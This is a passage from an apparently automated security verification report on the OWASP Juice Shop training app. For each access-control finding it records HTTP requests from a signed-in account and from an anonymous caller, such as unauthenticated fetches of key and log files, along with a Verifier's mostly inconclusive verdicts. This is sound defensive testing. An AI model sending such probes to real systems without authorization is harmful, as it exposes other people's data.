| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | not-reviewed | 2026-12-24 12:49 UTC | [F-136](../assessment/appsec-assessment-juice-shop-standard.html#t-136) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request this finding may not send.

Cross-run key `server.ts|CWE-862` · [test details](#details-t-136)

<a id="t-137"></a>
#### 🟦 T-137 · Hint update route is unguarded and accepts any fields — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-24 12:50 UTC | [F-137](../assessment/appsec-assessment-juice-shop-standard.html#t-137) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/Hints, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /api/Hints` | account-1 | 401, 994 bytes |
| 4 | `GET /api/Hints` | account-1 | 200, 99623 bytes |
| **5** | `POST /api/Hints` | account-1 | 401, 994 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-137-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 3** (owner creates the record) · `POST /api/Hints` as account-1 → 401, 994 bytes

```http
POST /api/Hints HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"text":"vrf9e24c275069223d4"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: error:1E08010C:DECODER routines::unsupported OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: error:1E08010C:DECODER routines::unsupported
```

**Normal request · step 5** (owner creates the record) · `POST /api/Hints` as account-1 → 401, 994 bytes

```http
POST /api/Hints HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/x-www-form-urlencoded

text=vrf9e24c275069223d4

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: error:1E08010C:DECODER routines::unsupported OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: error:1E08010C:DECODER routines::unsupported
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Hints/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Hints/:id

the agent said: "PUT /api/Hints/:id is unguarded and any account can modify a hint record it does not own"
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-137-poc.har`, `evidence/T-137-hint-update-route-is-unguarded-and-accepts-any-fields-http-1.png` · [test details](#details-t-137)

<a id="t-108"></a>
#### 🟦 T-108 · Confidential rule embedded in chatbot system prompt — routes/chat.ts:105

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-24 12:51 UTC | [F-108](../assessment/appsec-assessment-juice-shop-standard.html#t-108) |

Runtime test: no result. Agent's assessment: This finding concerns an LLM system prompt containing a confidential discount policy that could be extracted via prompt injection (CWE-200, LLM07).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: This finding concerns an LLM system prompt containing a confidential discount policy that could be extracted via prompt injection (CWE-200, LLM07).

Cross-run key `routes/chat.ts|CWE-200` · [test details](#details-t-108)

<a id="t-109"></a>
#### 🟦 T-109 · Current user endpoint returns arbitrary fields — routes/currentUser.ts:58

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-24 12:53 UTC | [F-109](../assessment/appsec-assessment-juice-shop-standard.html#t-109) |

Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **3** | `GET /rest/user/whoami` | anonymous | 200, 11 bytes |
| **4** | `GET /rest/user/vrf1476a74844a7cc91` | anonymous | 500, 2460 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-109-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 2** (signed-in account) · `GET /rest/user/whoami` as account-1 → 200, 118 bytes

```http
GET /rest/user/whoami HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

[body not kept: compared in code only (VER-057), 118 bytes]
```

**Attack · step 3** (without login) · `GET /rest/user/whoami` as anonymous → 200, 11 bytes

```text
Compared with the normal request in step 2: same status 200, a different answer, compared in code over the whole body, which is not kept.
```

```http
GET /rest/user/whoami HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"user":{}}
```

**Control · step 4** (random path next to it, without login) · `GET /rest/user/vrf1476a74844a7cc91` as anonymous → 500, 2460 bytes

```http
GET /rest/user/vrf1476a74844a7cc91 HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[body not kept: compared in code only (VER-057), 2460 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/whoami` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it.
- **Runtime test** — no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a ….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/whoami
Responses  crafted 200, 118 B · 200, 11 B · 500, 2460 B

the agent said: "whoami requires a signed-in session; without credentials it should not return the same data as a signed-in account"

experiment check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

</details>

Cross-run key `routes/currentuser.ts|CWE-200` · files: `evidence/T-109-poc.har`, `evidence/T-109-current-user-endpoint-returns-arbitrary-fields-http-1.png` · [test details](#details-t-109)

<a id="t-134"></a>
#### 🟦 T-134 · Coupon policy enforced only by LLM prompt — routes/chat.ts:101

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-24 12:55 UTC | [F-134](../assessment/appsec-assessment-juice-shop-standard.html#t-134) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `POST /rest/chat` | account-1 | 200, 110 bytes |
| 5 | `POST /rest/chat` | account-1 | 200, 156 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

Cross-run key `routes/chat.ts|CWE-862` · files: `evidence/T-134-poc.har` · [test details](#details-t-134)

<a id="t-012"></a>
#### 🟨 T-012 · Broken authorization — routes/memory.ts:15

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-639 · access control | needs-attention | 2026-12-24 11:26 UTC | [F-012](../assessment/appsec-assessment-juice-shop-standard.html#t-012) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/memories` | account-1 | 400, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-012-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 3** (owner creates the record) · `POST /rest/memories` as account-1 → 400, 30 bytes

```http
POST /rest/memories HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/x-www-form-urlencoded

caption=vrf28db8963da6dc5de

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"File is not passed"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories

the agent said: "POST /rest/memories trusts req.body.UserId instead of session identity, letting account-1 create a memory attributed to account-2; GET /rest/memories returns all memories including UserId so this is visible without per-user filtering."
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `routes/memory.ts|CWE-639` · files: `evidence/T-012-poc.har`, `evidence/T-012-broken-authorization-http-1.png` · [test details](#details-t-012)

<a id="t-049"></a>
#### 🟨 T-049 · Key, log and quarantine directories served — routes/keyServer.ts:14

**Undecided** · confidence low · 🟠 High, unchanged

**Review** Technical QA needs attention

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-049)

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-552 · access control | needs-attention | 2026-12-24 11:58 UTC | [F-049](../assessment/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Files accessible to outsiders not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 3, identical as compared in code (step 4).
- ✓ **Control:** random path next to it, without login: 404 (step 5), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-049; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **4** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **5** | `GET /encryptionkeys/vrf6a8bc93276f10aaf` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-9d85bb58f8bf0c61-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated GET to /encryptionkeys/jwt.pub returns the same 200 status and content-length as the same request made by a signed-in account, while a random path under the same route returns 404. This proves the key-serving route has no authentication or allow-list control, matching the finding: any file in the encryptionkeys directory can be fetched by name without being signed in.
```

**Normal request · step 3** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Signed-in account requests the key file and gets it successfully (200, 248 bytes).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: The identical request sent without any credentials returns the same 200 status and identical 248-byte length, showing t…
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 5** · `GET /encryptionkeys/vrf6a8bc93276f10aaf` as anonymous → 404, 1074 bytes

```text
Test agent: A request for a random, non-existent file name under the same route returns 404, confirming step 4's 200 reflects a rea…
```

```http
GET /encryptionkeys/vrf6a8bc93276f10aaf HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "Encryption key files are served without authentication; unauthenticated request should get identical file as a signed-in account would."
```

</details>

Cross-run key `routes/keyserver.ts|CWE-552` · files: `evidence/T-049-9d85bb58f8bf0c61-exchanges.json`, `evidence/T-049-9d85bb58f8bf0c61-poc.har`, `evidence/T-049-9d85bb58f8bf0c61-key-log-and-quarantine-directories-served-http-1.png`, `evidence/T-049-9d85bb58f8bf0c61-key-log-and-quarantine-directories-served-http-2.png`

##### 🟨 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-552 · access control | needs-attention | 2026-12-24 12:00 UTC | [F-049](../assessment/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Files accessible to outsiders not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 5, identical as compared in code (step 6).
- ✓ **Control:** random path next to it, without login: 404 (step 7), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-049; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Deviation:** Tested only variant-002 (/encryptionkeys/:file) per run scope; other named routes belong to separate runs.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **6** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **7** | `GET /encryptionkeys/vrfccc3878b88ff7a2c` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-dbb459292b0c6777-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 6.

```text
Test agent's account: An unauthenticated request to /encryptionkeys/jwt.pub returns the same 200 response as the same request made as a signed-in account, while a neighboring random filename returns 404. This shows the /encryptionkeys/:file handler serves files to any caller without checking for a session, confirming the access-control gap described in the finding.
```

**Normal request · step 5** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Signed-in account requests the key file and gets it (200, 248 bytes).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 6** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: Same request without any credentials returns the identical 200 response.
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 7** · `GET /encryptionkeys/vrfccc3878b88ff7a2c` as anonymous → 404, 1074 bytes

```text
Test agent: A random filename next to it returns 404, showing the match in step 6 is not a generic catch-all.
```

```http
GET /encryptionkeys/vrfccc3878b88ff7a2c HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "The /encryptionkeys/jwt.pub file is served without authentication, exposing key material to unauthenticated callers."
```

</details>

Cross-run key `routes/keyserver.ts|CWE-552` · files: `evidence/T-049-dbb459292b0c6777-exchanges.json`, `evidence/T-049-dbb459292b0c6777-poc.har`, `evidence/T-049-dbb459292b0c6777-key-log-and-quarantine-directories-served-http-1.png`, `evidence/T-049-dbb459292b0c6777-key-log-and-quarantine-directories-served-http-2.png`

<a id="t-041"></a>
#### 🟨 T-041 · Basket item update lacks ownership check — routes/basketItems.ts:68

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-24 12:11 UTC | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**Why not confirmed:** No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The evidence does not establish a conclusive result for this finding.
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/BasketItems` | account-1 | 401, 30 bytes |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **4** | `POST /api/BasketItems` | account-1 | 200, 156 bytes |
| **5** | `GET /api/BasketItems/9` | account-1 | 200, 154 bytes |
| 9 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (owner creates the record) · `POST /api/BasketItems` as account-1 → 200, 156 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":"2","quantity":1,"marker":"vrf03b270df90954868"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":9,"ProductId":1,"BasketId":"2","quantity":1,"updatedAt":"2026-12-24T12:08:29.638Z","createdAt":"2026-12-24T12:08:29.638Z"}}
```

**Normal request · step 5** (owner reads its record) · `GET /api/BasketItems/9` as account-1 → 200, 154 bytes

```http
GET /api/BasketItems/9 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"ProductId":1,"BasketId":2,"id":9,"quantity":1,"createdAt":"2026-12-24T12:08:29.638Z","updatedAt":"2026-12-24T12:08:29.638Z"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "PUT /api/BasketItems/:id lacks ownership check, allowing another user to modify a basket item they don't own by substituting its id."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-041-poc.har`, `evidence/T-041-basket-item-update-lacks-ownership-check-http-1.png` · [test details](#details-t-041)

<a id="t-064"></a>
#### 🟨 T-064 · IDOR / broken object-level authorization — server.ts:512

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-24 12:14 UTC | [F-064](../assessment/appsec-assessment-juice-shop-standard.html#t-064) |

**Why not confirmed:** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/passkey/credentials` | account-1 | 200, 11 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-064-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 5** · `GET /rest/passkey/credentials` as account-1 → 200, 11 bytes

```http
GET /rest/passkey/credentials HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's negative verdict failed the proof check: declare a hypothesis and cite a reference plus a fresh test attempt.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-064-poc.har`, `evidence/T-064-idor-broken-object-level-authorization-http-1.png` · [test details](#details-t-064)

<a id="t-069"></a>
#### 🟨 T-069 · Sensitive REST route registered without authentication — server.ts:679

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-24 12:18 UTC | [F-069](../assessment/appsec-assessment-juice-shop-standard.html#t-069) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `POST /rest/web3/submitKey` | anonymous | 401, 566 bytes |
| **6** | `POST /rest/web3/submitKey` | account-1 | 401, 566 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-069-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The route POST /rest/web3/submitKey has no authentication middleware registered. Both an unauthenticated request and a request from a logged-in normal account reach the same handler and receive byte-identical responses, proving the state-changing route is reachable without credentials. The handler itself only checks the submitted value against a fixed private key to mark a demo challenge solved a…
```

**Attack · step 4** · `POST /rest/web3/submitKey` as anonymous → 401, 566 bytes

```text
Test agent: Unauthenticated POST to the route with marker value
⟦Looks like you entered a non-Ethereum private key to access me.⟧: identical handler response without credentials
```

```http
POST /rest/web3/submitKey HTTP/1.1

{"key":"vrf9b28a345"}

HTTP/1.1 401 Unauthorized
content-type: application/json; charset=utf-8

{"success":false,"message":"⟦Looks like you entered a non-Ethereum private key to access me.⟧","status":{"id":9,"key":"nftUnlockChallenge","name":"NFT Takeover"
```

**Control · step 6** · `POST /rest/web3/submitKey` as account-1 → 401, 566 bytes

```text
Test agent: Same POST sent as a logged-in normal account for comparison
```

```http
POST /rest/web3/submitKey HTTP/1.1

{"privateKey":"vrf9b28a345"}

HTTP/1.1 401 Unauthorized
content-type: application/json; charset=utf-8

{"success":false,"message":"Looks like you entered a non-Ethereum private key to access me.","status":{"id":9,"key":"nftUnlockChallenge","name":"NFT Takeover"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-069-poc.har`, `evidence/T-069-sensitive-rest-route-registered-without-authentication-http-1.png` · [test details](#details-t-069)

<a id="t-110"></a>
#### 🟨 T-110 · Unauthenticated access to server log files — routes/logfileServer.ts:14

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2026-12-24 12:23 UTC | [F-110](../assessment/appsec-assessment-juice-shop-standard.html#t-110) |

**Why not confirmed:** No proof: the test ran, but the request as account-1 was not answered with content.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /support/logs/access.log` | account-1 | 404, 1036 bytes |
| **6** | `GET /support/logs/access.log` | anonymous | 404, 1036 bytes |
| **7** | `GET /support/logs/vrf0216821df16384af` | anonymous | 404, 1054 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-110-4b50cac238728c70-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer.

```text
Test agent's account: The route code serves any requested log filename without authentication, but no real log filename could be found in this deployment to retrieve actual content. All three comparison requests (signed-in account, unauthenticated, and a random control path) returned the same 404 ENOENT error, so no exposure was demonstrated and the finding remains unproven at runtime.
```

**Normal request · step 6** · `GET /support/logs/access.log` as anonymous → 404, 1036 bytes

```text
Test agent: Unauthenticated request for a guessed log filename returns 404 (file does not exist)
```

```http
GET /support/logs/access.log HTTP/1.1

HTTP/1.1 404 Not Found
content-type: text/html; charset=utf-8
```

**Control · step 5** · `GET /support/logs/access.log` as account-1 → 404, 1036 bytes

```text
Test agent: Same request as a signed-in account; response withheld but status matched the unauthenticated case
```

```http
GET /support/logs/access.log HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**Control · step 7** · `GET /support/logs/vrf0216821df16384af` as anonymous → 404, 1054 bytes

```text
Test agent: Request to an unrelated random path as a control; response withheld but status matched
```

```http
GET /support/logs/vrf0216821df16384af HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs/access.log` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — the request as account-1 was not answered with content.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the request as account-1 was not answered with content.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs/access.log
Responses  crafted 404, 1036 B · 404, 1054 B

the agent said: "An unauthenticated GET to /support/logs/{file} returns the same log file content as a signed-in account, showing no auth is required and exposing server log data."

experiment check: the request as account-1 was not answered with content
```

</details>

Cross-run key `routes/logfileserver.ts|CWE-200` · files: `evidence/T-110-4b50cac238728c70-poc.har`, `evidence/T-110-4b50cac238728c70-unauthenticated-access-to-server-log-files-http-1.png`, `evidence/T-110-4b50cac238728c70-unauthenticated-access-to-server-log-files-http-2.png` · [test details](#details-t-110)

<a id="t-127"></a>
#### 🟨 T-127 · Authenticated users can list all complaints — server.ts:411

